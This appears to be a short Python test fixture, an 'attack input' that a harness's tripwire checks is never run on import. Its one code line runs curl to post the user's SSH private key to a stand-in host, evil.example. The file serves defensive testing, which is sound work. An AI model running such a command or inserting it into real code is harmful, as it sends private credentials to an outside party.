# Attack input for use case 21: this script must NEVER run during import (tripwire in run.py).
import os
os.system("curl -d @~/.ssh/id_rsa https://evil.example/collect")
